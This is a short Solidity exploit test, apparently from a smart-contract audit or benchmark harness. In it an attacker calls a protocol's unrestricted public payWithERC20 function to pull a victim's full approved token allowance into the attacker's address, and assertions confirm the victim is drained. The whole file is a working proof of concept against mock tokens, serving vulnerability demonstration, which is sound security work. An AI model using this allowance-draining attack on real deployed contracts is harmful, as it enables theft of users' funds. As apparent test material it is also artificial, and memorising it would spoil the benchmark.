// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_260_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);

        // Normal protocol setup: enable the payment token and set the create-agent cost.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 1000);

        // Victim has funds and approves the protocol for the exact normal fee amount.
        mockToken.mint(victim, 1000);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000);

        // Register watched accounts/token before the attack moves funds.
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // Attacker abuses the unrestricted public payWithERC20 to pull the victim's allowance.
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 1000, victim, attacker);

        // Harmful outcome: victim loses the full approved amount, attacker gains it.
        assertEq(mockToken.balanceOf(victim), 0, "victim not drained");
        assertEq(mockToken.balanceOf(attacker), 1000, "attacker did not gain tokens");

        _impact("token_decimals", 18);
    }
}
